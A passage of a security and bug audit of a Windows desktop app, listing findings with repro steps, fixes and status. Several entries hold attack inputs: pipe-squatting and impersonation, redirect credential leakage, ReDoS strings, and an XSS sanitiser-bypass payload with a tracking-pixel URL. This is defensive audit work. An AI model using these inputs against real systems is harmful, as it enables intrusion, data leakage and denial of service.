  2. If two `applyMcp()` calls overlap (for example `toggleHttp` then `setPort`), the second `mcp_stop` finds nothing to stop because the first has not stored `Running` yet. The second `mcp_start` then fails on the pipe and overwrites `Running`. That drops the first `stop` sender, so the first server's tasks see `stop.changed()` as `Err` and exit. The result is no working listener, and the UI shows an error until the user toggles again.
- repro: Change the HTTP port twice quickly, or toggle HTTP on and off while MCP is running. The pipe errors in the status line.
- fix: Serialise `mcp_start`/`mcp_stop` with an async mutex in `Mcp`. In `mcp_stop`, wait for the accept tasks to finish (join handles) before returning. Serialise `applyMcp` in the frontend.
- effort: M
- reviewer id: RN-11
- **Status: fixed (6G, Medium round)**, test/notes: mcpnet.test.ts (serial queue); Rust side untested (needs a live AppHandle)

### AUD-050 | Medium | `kit-mcp.exe` connects to the pipe without verifying the server and lets it impersonate the user

- where: app/kit-mcp/src/main.rs:89-101 (`CreateFileW`), :22-49
- what: The pipe name is derived from the user's SID, but pipe names live in a global namespace. On a multi-user PC another user (or a sandboxed process) can create `\\.\pipe\kit-mcp-<victim SID>` before Kit starts. In that case Kit's own `first_pipe_instance(true)` only reports an error. `kit-mcp.exe` would connect to the squatter and send it every request (tool arguments, file paths) and accept its answers as Kit's (prompt injection into the agent). `CreateFileW` passes no `SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION`, so the default impersonation level lets the server impersonate the connecting client.
- repro: [INFERENCE] as another user create the pipe first, then start an MCP client as the victim.
- fix: Open with `FILE_FLAG_OVERLAPPED | SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION`. After connecting, check `GetNamedPipeServerProcessId` and that the process token's SID equals the current user (or the exe path equals Kit). Create the server pipe with `FILE_FLAG_FIRST_PIPE_INSTANCE` (done) and surface the squatting error in the UI (it is shown).
- effort: M
- reviewer id: RN-12
- **Status: fixed (6G, Medium round)**, test/notes: kit-mcp `cargo test` (same-user pid check, in-process pipe)

### AUD-051 | Medium | Cloud/other-API text responses are corrupted when a multi-byte character is split between read chunks

- where: app/src-tauri/src/ai.rs:451 (`ai_oauth_post`), :688 (`ai_form`), :731 (`ai_fetch_file` error text); contrast `ai_http` :388-397 which carries incomplete sequences
- what: `read_body` hands over arbitrary chunks (`InputStreamOptions::Partial`). These three paths decode each chunk with `from_utf8_lossy` and append, so a character split across chunks becomes `U+FFFD`. `ai_form` carries cloud transcription and DeepL document answers, so non-ASCII transcripts (Japanese, Russian, emoji) are silently altered, and JSON can break. In `ai_http` the carry logic has its own flaw: after an invalid byte in the middle, `valid_up_to` stays at that position, so all later data is held back and never emitted or returned.
- repro: Cloud transcription of a long non-Latin recording through `ai_form`. A character landing on a 64 KiB chunk boundary appears as `�`.
- fix: Collect `Vec<u8>` and decode once at the end (`String::from_utf8_lossy`), or share the carry helper from `ai_http`. In the helper, use `error_len()` to drop or replace invalid bytes instead of stalling.
- effort: S
- reviewer id: RN-14
- **Status: fixed (6G, Medium round)**, test/notes: Rust `ai::tests`

### AUD-052 | Medium | Redirects are followed to any host: allow-lists apply to the first URL only, and credentials may follow

- where: app/src-tauri/src/ai.rs:284-292 (`send`: `HttpBaseProtocolFilter` default `AllowAutoRedirect`), :97-99 (`model_host_ok`); currency.rs:218-225; songid.rs; netspeed.rs `make_client`
- what: Cloud hosts, user servers, MODEL_HOSTS, ECB, iTunes and Shazam are checked once, on the request URL. WinRT follows redirects, so a compromised or open-redirect response from an allowed host can send the request to any host or scheme the stack accepts. The comment for model downloads says redirects are intended (CDNs). With a sha256 this is fine. `ai_http`/`ai_form` send `Authorization` (Bearer API key) and the filter forwards custom request headers on redirect [INFERENCE: not verified how `HttpBaseProtocolFilter` treats custom headers across origins]. Also `ai_model_download` accepts `sha256: null` (verification is optional in the backend).
- repro: Point a configured server (or a local test mock) at a 302 to `http://127.0.0.1:<port>/`. Check whether the key header arrives.
- fix: Set `filter.SetAllowAutoRedirect(false)` for API calls and handle redirects manually: re-check `allowed()`, and drop key headers when the host changes. Require `sha256` in `ai_model_download`.
- effort: M
- reviewer id: RN-15
- **Status: fixed (6G, Medium round)**, test/notes: stricter than asked on three paths: `currency.rs`, `songid.rs`, `netspeed.rs` now refuse all redirects instead of re-checking each hop (behaviour change if a service ever redirects); API calls re-check every hop and drop credentials on host change. Rust `ai::tests`

### AUD-053 | Medium | Release workflow: unpinned third-party actions, no tests, no checksums or signing, with `contents: write`

- where: .github/workflows/release.yml:1-62
- what: `dtolnay/rust-toolchain@stable` and `swatinem/rust-cache@v2` are mutable refs, and checkout/setup-node are tag-pinned only; all run with a write-capable token that creates the release. `choco install unzip` is unpinned. No `cargo test`, `npm test`, type-check or `cargo deny/audit` run before publishing. `npm ci` runs lifecycle scripts. The tag check only compares `tauri.conf.json`, not `Cargo.toml`/`package.json`/kit-mcp versions, and does not require the tag to be on the default branch. Installer and portable zip are published unsigned, with no SHA256SUMS, so users and the app cannot verify them (SmartScreen warnings are likely). The engine fetch has the problem in RN-02.
- repro: Read the workflow.
- fix: Pin actions to commit SHAs, add a test/lint job as `needs:` of the release job, run `cargo deny check`, publish `SHA256SUMS` (and sign the installer if a certificate exists), check all version files, restrict `contents: write` to the publish step.
- effort: M
- also reported as: TS-08
- reviewer id: RN-16
- **Status: PARTLY fixed (6G, Medium round)**, test/notes: release.yml: actions pinned to SHAs, read-only build job and a separate publish job, version/branch checks, cargo-deny (bans+sources block), SHA256SUMS. STILL OPEN: installer is unsigned (needs a certificate); `choco install unzip` and the `stable` Rust channel are not version-pinned; advisories/licenses only warn until the owner decides on `chrono` and MPL-2.0

### AUD-054 | Medium | Recorder state machine has no try/finally and can stay stuck in `recording` / `finishing`

- where: app/src/lib/recorder.svelte.ts:49-117 (`startScreenRecordingWith`, `startAudioRecording`), :32-47 (`finish`)
- what: `rec.status` is set to "recording" and "finishing" before several awaits that can reject: `chooseEncoder`, `getCurrentWindow().minimize()`, `uniquePath(tempDir())`, `runProcess` (ffmpeg missing, or the `beforeRun` hook), `makeOutputDir`, `runCapture`, `fileSize`. None of them is wrapped. If one throws, `rec.status` never returns to "idle". Every later start returns early at `if (rec.status !== "idle") return`, so recording is dead until Kit is restarted. With `hideKit`, the window also stays minimized. On the GPU-failure retry path and the audio failure path the empty `kit-recording.*` temp file is left behind (zero-byte files pile up in the temp folder).
- repro: Remove or lock ffmpeg.exe, start a screen recording with "hide Kit": the window minimizes and the UI stays in "recording".
- fix: Wrap the body in try/catch/finally that resets `rec.status`/`rec.kind`, restores the window, shows the error, and removes empty temp files.
- effort: S
- reviewer id: LS-03
- **Status: fixed (6G, Medium round)**, test/notes: not testable in node (Svelte runes + Tauri APIs)

### AUD-055 | Medium | Mid-stream errors from AI providers are swallowed, and the answer comes back truncated without notice

- where: app/src/lib/aitransport.ts:21-30 (`listen("ai-chunk")` → `onText`), app/src/lib/ai.ts:~330-345 and ~385-400 (`handle` throws `AiError` for `{"error":…}` / `type:"error"` events inside the `onText` callback)
- what: The SSE `handle` throws when a stream event carries an error. That throw happens inside the Tauri event-listener callback, not inside the awaited `invoke`. It ends up as an uncaught listener exception; the stream continues and `chat()` returns the partial `text` with `finish` undefined and no error. Providers such as OpenRouter and Anthropic do send errors mid-stream after HTTP 200. The non-streaming OpenAI path also returns `""` without an error when a 200 body holds `{error:…}`, and `chatAnthropic` has no protocol check either.
- repro: Streamed summary with a provider that emits `{"error":{"message":"quota"}}` after a few tokens: the UI shows the partial text as if complete.
- fix: In the stream handlers record the error in a local variable instead of throwing, and rethrow after `await tp.stream(...)` returns. Also treat a 200 body with an `error` field and empty text as an error.
- effort: S
- reviewer id: LS-08
- **Status: fixed (6G, Medium round)**, test/notes: ainet.test.ts

### AUD-056 | Medium | Starting a second model download while one is running makes the old download resolve the new dialog with the wrong model path

- where: app/src/lib/aimodels.svelte.ts:35-45 (`ensureModel`), :51-79 (`startDownload`), :40-43 (`close`)
- what: `ensureModel()` for model B calls `pending(null)` and replaces `modelDialog.def` while model A's `startDownload()` is still awaiting `ai_model_download`. When A finishes, it runs `close(pathOfA)`, which resolves `pending`, now B's promise, with A's folder. Tool B then opens A's model folder (wrong or missing file), and B's dialog closes without a download. Reachable with background (setup) downloads, MCP-started jobs, or two tools needing models at once.
- repro: Start Remove Background (model u2netp) and, while the dialog is downloading, trigger an Auto Blur run that needs yunet via another path (MCP job).
- fix: Make `ensureModel` queue while a dialog is open (single in-flight dialog), and make `close()` check that the finishing download's `def.id` equals the current `modelDialog.def.id`.
- effort: S
- also reported as: RN-21
- reviewer id: LS-09
- **Status: fixed (6G, Medium round)**, test/notes: ainet.test.ts (`createSerial`)

### AUD-057 | Medium | A failing startup call leaves a blank window with no error

- where: app/src/main.ts:22-27 (`await initSettings(); await initTools(); mount(App…)`), app/src/lib/state.svelte.ts:84-90 (`initSettings` → `defaultOutputRoot()`)
- what: The top-level awaits are not wrapped. If `default_output_root` rejects (Documents folder missing or redirected and offline, permission problem) or `initTools()` throws, `mount()` is never reached. The user sees an empty webview and nothing is logged to the UI. The same code runs only in non-pixel mode.
- fix: try/catch around the init sequence, mount anyway with a fallback output root, and show an error banner.
- effort: S
- reviewer id: LS-10
- **Status: fixed (6G, Medium round)**, test/notes: ainet.test.ts (`runStartup`)

### AUD-058 | Medium | Song Identifier fetches artwork URLs from arbitrary https hosts directly in the webview (bypasses the Rust allow-list); no CSP

- where: app/src/lib/songid.ts:132, 164-167 (`isHttps`, `artwork`), app/src/components/tools/SongIdTool.svelte:394-400 (`fetch(m.artwork)`) and `<img src=…>` at :869, :991, app/src-tauri/tauri.conf.json:28 (`"csp": null`)
- what: `parseRecognition` accepts any `https://<host>` artwork URL from the service response. The webview itself requests it (img and `fetch`), not the Rust `songid_*` commands with their allow-list. A compromised or spoofed recognition response can make Kit contact any host (IP/User-Agent leak, tracking pixel). Because the webview has no Content-Security-Policy, nothing limits other loads either. The README rule is that online features go through the registry/allow-list.
- fix: Restrict artwork to a fixed host allow-list (`is1-ssl.mzstatic.com`, `*.mzstatic.com`, `images.shazam.com`) or fetch it through a Rust command, and set a restrictive CSP in tauri.conf.json.
- effort: S
- reviewer id: LS-11
- **Status: fixed (6G, Medium round)**, test/notes: Rust `artwork_hosts`, mcpnet.test.ts. The yt-dlp link thumbnail in Song ID is still an https image (CSP `img-src https:`)

### AUD-059 | Medium | HTML minifier turns non-breaking spaces into plain spaces (and trims them)

- where: app/src/lib/codefmt.ts:304-307 (`t.s.replace(/\s+/g, " ")`, `isBlockTok` trims); same `/\s/` in `minifySql`
- what: JS `\s` includes U+00A0 and the em/en spaces. A literal NBSP in text (`a␣␣b`, `<span>x</span>␣<span>y</span>`, `<p>␣lead</p>`) is collapsed or deleted. This changes rendering, and it is not the "whitespace" HTML collapses.
- repro: `minifyMarkup("<p>a\u00a0\u00a0b</p><p>\u00a0lead</p>")` returns `<p>a b</p><p>lead</p>`.
- fix: collapse only `[ \t\r\n\f]+`.
- effort: S
- reviewer id: PA-04
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-060 | Medium | Subtitles in legacy encodings are decoded as Windows-1252 without notice (mojibake written into new files)

- where: app/src/lib/subtitles.ts:11-18 (`decodeSubtitle`); used by lib/tools/p2b.ts:384, components/tools/ai/TranslatorFiles.svelte:75, components/tools/ai/TtsTool.svelte:94
- what: UTF-8 that fails strict decoding falls straight back to windows-1252. CP1251 (Russian), CP1253, CP1250, CP1255, CP1256 and CJK files turn into garbage (`Привет` → `Ïðèâåò`). The retime tool writes this garbage into its output; the translator and TTS tools send it on. UTF-16 without a BOM comes out as text with NUL characters.
- repro: `decodeSubtitle(Uint8Array.from([0xcf,0xf0,0xe8,0xe2,0xe5,0xf2]))` returns `Ïðèâåò`.
- fix: return the detected encoding and offer an encoding picker (or detect using byte statistics, e.g. a chardet-like heuristic); for the fallback show a "decoded as Windows-1252" notice; detect UTF-16 without BOM by NUL pattern.
- effort: M
- reviewer id: PA-05
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts (UTF-8/CP1251, UTF-16, Greek); Hebrew, Arabic and CJK detection untested; detection plus a notice, no encoding picker

### AUD-061 | Medium | Mock Data regex-pattern parser is O(n²) on `{` and throws RangeError on deep or wide patterns; the pattern comes from imported schema files

- where: app/src/lib/mockdata.ts:573, :606, :633 (`s.slice(i).join("")` for every quantifier check), :652-660 (`maxLen` spread, deep recursion), `sanitizeSchema` at :214 (no pattern or column limits)
- what: a pattern of `{` repeated n times calls `slice().join()` on a growing tail at every character: 20,000 characters take 2.1 s, 40,000 take 9.4 s (extrapolated: a 200 KB schema file hangs the UI for minutes). It is reached on import/preview (`compile`). `((((…))))` at depth 20,000 and 200,000 alternatives throw `RangeError: Maximum call stack size exceeded` (caught only by the generic catch, shown as an odd message).
- repro: `parseRegex("{".repeat(40000))` (about 9 s) and `parseRegex("(".repeat(20000)+"a"+")".repeat(20000))` (RangeError).
- fix: keep an index into the code-point array and test the `{n,m}` shape with a sticky regex on the original string instead of slicing; cap pattern length (for example 2,000), group depth (for example 50) and the number of alternatives; cap column count in `sanitizeSchema`.
- effort: S
- reviewer id: PA-06
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-062 | Medium | Extractor: quadratic URL trimming and phone regex freeze the UI on pasted garbage

- where: app/src/lib/extractor.ts:94-98 (`trimUrl`), :126 (phone regex)
- what: `trimUrl` runs two full-string regex matches for every trailing `)`: `http://x` followed by 50,000 `)` takes 2.8 s (about 11 s at 100,000). The phone regex `(?<![\w+.\/:-])(?:\+|00)?\(?\d[\d \t().\/-]{5,}\d(?![\w.\/:-]*\w)` is quadratic on `1-1-1-…x`: 50,000 pairs take 2.1 s. Both run synchronously in the UI [INFERENCE: I did not trace whether the Extractor runs in a worker].
- repro: `extract("http://x"+")".repeat(50000), ["url"], {unique:false,sort:false,maskCards:false})`; `extract("1-".repeat(50000)+"x", ["phone"], …)`.
- fix: count parentheses once and strip in one pass; bound the phone run (`{5,30}`) or scan manually; run extraction on bounded line lengths.
- effort: S
- reviewer id: PA-07
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-063 | Medium | Whitespace-run regexes are quadratic (document tidy, translation tokens), so one crafted line hangs the UI

- where: app/src/lib/doctext.ts:28-30 (`tidy`: `/[ \t\u00a0]+\n/g`), :95-105 (markdown heading `^#{1,6}\s+(.+?)\s*#*\s*$`, cubic); app/src/lib/subtitles-translate.ts:12 (`CUE_TOKEN`), app/src/lib/texttranslate.ts:7 and :9-25 (`TXT_TOKEN`, `MD_TOKEN`, each with `[ \t]*(?:\r\n|\n|\r)[ \t]*`); app/src/lib/subtitles.ts:122 (`plainText` `/<[^>]*>/g`); app/src/lib/codefmt.ts:53-84 (`detectLang`)
- what: a long run of spaces/tabs with no newline makes these regexes scan the whole remaining run from every start position. `tidy(" \t".repeat(100000)+"x")` took 31 s; `CUE_TOKEN`/`TXT_TOKEN` on 50,000 spaces about 1.5-1.8 s; `MD_TOKEN` on `<a<a…`/`](](…` about 2.9 s; heading line `# a`+2000 spaces+`x` 1.8 s; `plainText("<".repeat(100000))` 6.5 s; `detectLang("[".repeat(60000))` 2.3 s. A TXT/MD/DOCX/SRT file opened in Summarize, Ask a Document or the translators can lock the UI with no way to cancel.
- repro: `tidy(" \t".repeat(100000)+"x")`; `skeletonMd("# a"+" ".repeat(2000)+"x")`; `plainText("<".repeat(100000))`.
- fix: write `tidy` as a line pass (`split("\n").map(l=>l.replace(/[ \t\u00a0]+$/,""))` is still quadratic on a single run, so use a manual trailing-space trim), anchor the token regexes with a possessive-style lookahead or a manual scan, cap line length before regex work, and process in a worker.
- effort: M
- reviewer id: PA-08
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-064 | Medium | Time & Date calculator reports "ok" with NaN or out-of-range dates, and business-day counts can run for minutes

- where: app/src/lib/timedate.ts:735-752 (`parseCalc`), :150-159 (`addBusinessDays`)
- what: `today + 99999999999 years` returns `ok:true` with `value: null` (NaN); `civilParts` then shows `NaN-NaN-NaN`. `today + 99999999999 days` gives `8640001797897600000` (beyond the Date range). Also `addBusinessDays` is a day-by-day loop: `+ 300000000 business days` takes 2.3 s, a larger number takes minutes (hang with no cancel, evaluated live in `CalcTab.svelte`, with holiday lookups on top).
- repro: `parseCalc("today + 99999999999 years", Date.now())` returns `{ok:true,value:NaN…}`; `parseCalc("today + 300000000 business days", Date.now())` takes seconds.
- fix: after the loop reject non-finite or out-of-range results (`|v| > 8.64e15`, years 1..9999) with an error message; cap `n` (for example 3,650,000 business days) or compute whole weeks arithmetically.
- effort: S
- reviewer id: PA-09
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-065 | Medium | `probe()` caches results per path forever, so files changed or replaced during a session use stale metadata

- where: app/src/lib/media.ts:26-35
- what: the cache is keyed by path only and is never invalidated on success. When a tool overwrites a file in place (Remove Metadata "Overwrite original files", editors) or the user replaces a file on disk, later runs use the old duration, size, rotation and audio info. This feeds scale/crop/progress and `-t`/`-ss` limits, so the output is wrong without a message.
- repro: run a tool on `C:\a.mp4`, replace the file with a different video, run the tool again without restarting: `probe` returns the first file's data. [INFERENCE: not run; follows from the code.]
- fix: key by path + size + mtime (stat), or drop the entry when a job finishes or when files are re-added.
- effort: S
- reviewer id: PA-10
- **Status: PARTLY fixed (6G, Medium round)**, test/notes: cache keyed by path+size, `forgetProbe` added; a replacement file of the same size is still not detected (no mtime command in the backend). Untested

### AUD-066 | Medium | ONNX client keeps a dead model after the worker crashes ("Model is not loaded" until restart)

- where: app/src/lib/onnx.ts:49-55 (`worker.onerror` sets `worker = null`) and :76-97 (`cache`)
- what: after a worker crash (WASM OOM on large models), `call()` starts a fresh worker with no sessions, but the `cache` still returns the old `Model`. Every later `run` fails with "Model is not loaded." until the app restarts. Also the 4-entry eviction (`cache.size > 4`) disposes a model that another running job may still be using.
- repro: [INFERENCE] run Remove Background on a huge image until the worker dies, then run it again.
- fix: clear `cache` in `onerror`, or have `Model.run` reopen when the worker reports an unknown key; reference-count sessions before evicting.
- effort: S
- reviewer id: PA-11
- **Status: fixed (6G, Medium round)**, test/notes: untested (needs a Worker)

### AUD-067 | Medium | XML→JSON converts version-like text to numbers

- where: app/src/lib/dataconv.ts:171-183 (`xmlParser`: `parseTagValue: true`, `parseAttributeValue: true`)
- what: `<v>1.10</v>` becomes `1.1`, `<s>+5</s>` becomes `5`, `<r>1e3</r>` becomes `1000`, and long numeric ids over 15 digits stay strings, so behaviour is inconsistent. Versions, ids and codes change silently on conversion.
- repro: `convertData("<a><v>1.10</v><s>+5</s><r>1e3</r></a>","xml","json").out` gives `1.1`, `5`, `1000`.
- fix: default `parseTagValue/parseAttributeValue` to false (strings) or offer an "infer types" option that is off by default.
- effort: S
- reviewer id: PA-12
- **Status: fixed (6G, Medium round)**, test/notes: already fixed by the AUD-014 work (`2.10`, `+5`, `1e3` stay text); numbers that print back exactly still become numbers, existing tests pin that

### AUD-068 | Medium | File Type Detector reports "extension doesn't match" for ordinary text files, and "fix" saves a copy as `.txt`

- where: app/src/lib/filetype.ts:102-127 (`textKind`, `TEXT_EXT`), used by lib/tools/p2b.ts:1020-1040
- what: any text file whose extension is not in the short `TEXT_EXT` list (`.rb`, `.kt`, `.xsd`, `.jsonl`, `.xhtml`, `.xsl`, `.swift`, `.sln`, …) is detected as "Plain text / txt", and then `mismatch` is true. The tool prints "⚠ The extension '.rb' doesn't match. This is really a .txt file", and with "Save copies with the correct extension" it writes `name.txt`. A content sniffer can't know a text file's extension.
- repro: `detectType(new TextEncoder().encode("puts 1\n"), "a.rb")` returns `ext: "txt"` with `.rb` not in `alt`.
- fix: for generic text results return `alt` = "any text extension" (a flag such as `generic: true`) and skip the mismatch warning/fix; same for XML (`.xsd/.xsl/.wsdl`) and `.xhtml`.
- effort: S
- reviewer id: PA-13
- **Status: fixed (6G, Medium round)**, test/notes: parsers2.test.ts

### AUD-069 | Medium | Blur Faces for video can skip the last sampled frame(s) (race between `listDir` and process end)

- where: app/src/lib/facesvideo.ts:66-80
- what: `names` is listed, then `finished = res !== null` is read after the `await`. If ffmpeg exits while the list call is in flight, `finished` is true but `names` is stale (it lacks the last frame files). The loop processes only the stale list, then `break`s, so the last sample(s) are never scanned for faces. The only cover is the `tail` hold of a track found earlier. For a privacy tool this is a silent miss. [INFERENCE on timing: the window is the `listDir` latency per 80 ms loop.]
- fix: read `finished` before listing (`const finished = res !== null; const names = …`), or list once more after `await running` and process what remains.
- effort: S
- reviewer id: PA-14
- **Status: fixed (6G, Medium round)**, test/notes: untested (timing race)

### AUD-070 | Medium | Blur Faces video output keeps the source's container metadata (GPS, creation time, device)

- where: app/src/lib/facesvideo.ts:129-133 (ffmpeg args have no `-map_metadata -1` and no `-map_chapters -1`)
- what: ffmpeg copies global metadata from the first input by default. The privacy tool's output MP4/MOV therefore keeps `location`, `creation_time`, `com.apple.quicktime.*` and so on. The image path is clean (canvas export), and Adjust Image already passes `-map_metadata -1`. [INFERENCE: standard ffmpeg default; not run against a sample file.]
- fix: add `-map_metadata -1 -map_chapters -1` (or an option "keep metadata", default off) to both `attempt()` argument lists.
- effort: S
- reviewer id: PA-15
- **Status: fixed (6G, Medium round)**, test/notes: untested

### AUD-071 | Medium | Metadata editor lets the user add `System:`/`File:` tags such as `FileName` or `Directory`, which rename or move the original

- where: app/src/lib/exiftoolview.ts:231 (`TAG_RE`), :239-262 (`validateChange`); components/tools/MetadataTool.svelte:167-178 (`stageAdd`)
- what: the code comment says "renaming/moving is not offered" (`FILE_WRITABLE`), but the "Add tag" box accepts any `Group:Tag`. `System:FileName` / `File:Directory` pass validation and are written with `-System:FileName=...`; in overwrite mode that renames or moves the original, after which the re-read fails with a confusing error. The value is not checked against `listw` for added tags.
- repro: add tag `System:FileName` value `x.jpg` in the Metadata tool with "Overwrite" on. [INFERENCE: ExifTool semantics, not run.]
- fix: in `validateChange` reject groups `System`, `File` (except the names in `FILE_WRITABLE`), `ExifTool`, `Composite` and the tags `FileName`, `Directory`, `HardLink`, `SymLink`, `TestName`.
- effort: S
- reviewer id: PA-16
- **Status: fixed (6G, Medium round)**, test/notes: rustfs.test.ts (`lockedTag`)

### AUD-072 | Medium | Failed or cancelled jobs leave partial/corrupt outputs in the output folder, listed as nothing but still on disk

- where: `app/src/lib/jobs.svelte.ts:103-106,220-222` (only `temps` are removed), every tool that calls `ctx.out()` then `ctx.ffmpeg()/exec()` (`video.ts`, `audio.ts`, `images.ts`, `pdf.ts` split/pdf-to-images dirs, `p2b.ts` split-video/split-image/gif frames/favicon dirs, `docs.ts` zip/7z archives).
- what: `ctx.out()` just returns a free path; ffmpeg/7z write straight into it. If the process is killed (Cancel), crashes, or the encoder fails midway, the half-written `*.mp4`, `*.zip`, `*-parts/`, `*-frames/` stays in the dated output folder with a normal name and looks like a valid result (ffmpeg commonly leaves a truncated but playable-looking file). Only remove-metadata (images.ts:339-342) cleans up after itself.
- repro: start Compress Video on a long file, press Cancel at 40 %; the partial `x-compressed.mp4` stays. Same when a later file of a batch fails midway.
- fix: let `ctx.out()` register the path in a per-job "owned outputs" list; in `run()` delete every registered output (file or dir) that is not in `job.outputs` when the unit fails/cancels (or write to `tmp` and `movePath` on success).
- effort: M
- reviewer id: TL-02
- **Status: fixed (6G, Medium round)**, test/notes: tools-a.test.ts (`partialsToClean`); the runner moves leftovers to the Recycle Bin; runner itself untested

### AUD-073 | Medium | Extract Frames and GIF Tools "Split into frames" fail (and leave a stray file) when the video name contains `%`

- where: `tools/video.ts:604-610`, `tools/p2b.ts:549-551`.
- what: the output pattern is `<out dir>\frame-%05d.png` and the dir is named after the source (`<stem>-frames`). ffmpeg's image2 muxer parses the whole path as a printf pattern, so a `%` in the folder name breaks it.
- repro: Extract Frames on `50% off.mp4`. Reproduced with ffmpeg: `…\50% off-frames\frame-%05d.png` → "does not contain an image sequence pattern or a pattern is invalid", exit 234, and a file literally named `frame-%05d.png` is left in the folder.
- fix: escape `%` as `%%` in the directory part of the pattern (or write frames into a `%`-free tmp dir and move). Same helper for gif-tools.
- effort: S
- reviewer id: TL-03
- **Status: fixed (6G, Medium round)**, test/notes: tools-a.test.ts, checked with real ffmpeg

### AUD-074 | Medium | Markdown to PDF: denylist HTML sanitiser, no CSP, remote content fetched although registered `network: "none"`

- where: `tools/docs.ts:75-102,121-135,136`; `printpdf.rs:21-60` (hidden WebView2 window with JavaScript and network, loading the generated file).
- what: `markdownToHtml` removes a fixed list of tags/`on*`/`javascript:` attributes, then the page is loaded in a full browser engine. No CSP is emitted, so `![](https://tracker/x.png)`, `<img src=//…>`, `<svg><image href=http…>` or `url()` in `style=` attributes are fetched while printing (IP/read receipt leak from an untrusted .md; works offline-gracefully but contradicts `network:"none"`, so it is also exposed over MCP when "allow online" is off). Denylist can be bypassed in the saved HTML (`href="java&#9;script:…"` survives the `^\s*javascript:` test because the attribute value is entity-decoded to contain a TAB) and `file:///` images (`<img src="file:///C:/Users/…/x.png">`) from the md are embedded into the PDF. Parse→filter→serialise→re-parse is also the classic mXSS pattern `[INFERENCE: not exploited]`.
- repro: .md containing `![](https://example.invalid/pixel.png)`: the print window requests it. `[a](java&#9;script:alert(1))` is kept in the "Also save as HTML" file.
- fix: add `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src data: file:; style-src 'unsafe-inline'">` to the template (template is ours, so it holds even if the sanitiser is bypassed) and use a real sanitiser (DOMPurify) with a URL-scheme allow-list; if remote images are a feature, mark the tool `optional` and make it opt-in.
- effort: M
- reviewer id: TL-04
- **Status: fixed (6G, Medium round)**, test/notes: tools-b.test.ts. Behaviour change: remote and absolute-path images and active HTML in Markdown are no longer rendered

### AUD-075 | Medium | Compress Images may hand back the original with all metadata (GPS) and swallows the failure

- where: `tools/images.ts:108-114` (note at :78 says "Location and camera data are removed").
- what: when the re-encode is not smaller (same format, no resize) the original bytes are copied to the output. The strip step runs only for `jpg|png|webp` and its error is dropped (`.catch(() => {})`). For AVIF, TIFF, BMP (all accepted and kept by "Keep format") the copy keeps EXIF/GPS untouched; for jpg/png/webp a failing strip does too. The user is told only "already well compressed", i.e. believes privacy data was removed. The copy also streams the whole file through JS (`readFile`→`writeFile`) which is heavy for big TIFFs.
- repro: Compress Images on a small GPS-tagged `.tiff` or `.avif` (or a `.jpg` that `strip_metadata` rejects): output contains GPS tags.
- fix: for non-jpg/png/webp use ExifTool (same path as remove-metadata) or fail/notify; if `stripMetadata` throws, say "metadata could not be removed" in a note (and mark the file result partial); use a native copy command instead of read/write via IPC.
- effort: S
- reviewer id: TL-05
- **Status: fixed (6G, Medium round)**, test/notes: logic is in Svelte-coupled tool code, untested

### AUD-076 | Medium | Add Page Numbers and Watermark PDF ignore page rotation and CropBox

- where: `tools/pdf.ts:310-326` (watermark), `tools/pdf.ts:368-374` (page numbers).
- what: both use `page.getSize()` (MediaBox width/height) and draw in unrotated user space. Verified with pdf-lib: for a page with `/Rotate 90` and a CropBox, `getSize()` returns `{600,800}` (rotation and CropBox ignored). On landscape-scanned/rotated pages the number or watermark appears on a side edge of the displayed page, and on PDFs produced by Kit's own Crop PDF (which only sets a CropBox, pdfedit.ts:61-71) the numbers/text can fall outside the visible area. No warning is shown.
- repro: rotate pages 90° with Rotate PDF (or open a landscape scan with `/Rotate 90`) → Page Numbers "bottom centre" ends up on the left/right edge; crop a PDF with Crop PDF, then number it.
- fix: take `page.getRotation()` and `getCropBox()` into account (translate/rotate the drawing matrix like `stampPdf` in pdfedit.ts does).
- effort: M
- reviewer id: TL-06
- **Status: fixed (6G, Medium round)**, test/notes: tools-b.test.ts

### AUD-077 | Medium | Organize PDF and Redact PDF copy pages one at a time: shared fonts/images are duplicated per page

- where: `pdfedit.ts:50-55` (`buildPdf`), `pdfedit.ts:241` (`redactPdf` unboxed pages).
- what: `out.copyPages(doc, [i])` is called once per page, and every call uses a new object copier, so each copied page drags its own copy of every shared resource (fonts, logos, ICC profiles). Reproduced with pdf-lib: 30 pages sharing a 500 KB stream: source 8.5 KB (stream compresses), per-page copy 77 KB vs one-call copy 8.5 KB (9× larger; the factor equals the number of pages).
- repro: Organize PDF → extract/reorder 100 pages of a document with embedded fonts → result is many times larger than the input.
- fix: call `copyPages(doc, indices)` once per source document, then `addPage` in the desired order and apply rotation afterwards (same for redactPdf's unboxed pages).
- effort: S
- reviewer id: TL-07
- **Status: fixed (6G, Medium round)**, test/notes: tools-b.test.ts

### AUD-078 | Medium | Redact PDF boxes for found text are estimated by character count, so partial text can stay visible; hits split across text runs or rotated text are missed

- where: `pdfedit.ts:194-218` (`findText`), `pdfedit.ts:220-225` (presets run per text item).
- what: box x/width = `(match.index / str.length) * item.width`, i.e. assumes equal glyph widths (wrong for proportional fonts: `iii` vs `WWW`) with only 15 % font-height padding; vertical/rotated text uses `tx[2],tx[3]` only for height so boxes are wrong. Patterns (phone/IBAN/e-mail) are matched inside a single pdf.js text item, so a number split across runs (common in justified text, tables) is not found at all. The result is a rasterised page with a black box that may cover only part of the secret, presented as "truly removed".
- repro: redact an IBAN or e-mail in a proportional font such as Times: the black box ends short/long of the string; split a number across two runs → "no matches".
- fix: compute per-match rectangles from glyph advances (`pdfjs` `textContent` has per-item `width`; use canvas `measureText` with the item's font or the page's glyph positions) and match across concatenated items; always show the user the boxes for manual adjustment and warn about unmatched presets.
- effort: M
- also reported as: UB-03
- reviewer id: TL-08
- **Status: fixed (6G, Medium round)**, test/notes: tools-b.test.ts. Boxes are still estimates (canvas font may differ from the embedded one); the panel tells the user to check each box

### AUD-079 | Medium | Passwords are passed on the command line (visible to other local processes)

- where: `tools/pdf.ts:250-252` (`--user-password=`), `:273` (`--password=`); `tools/docs.ts:219-221,251` (`-p<password>`); `tools/p2b.ts:1126,1178,1183`.
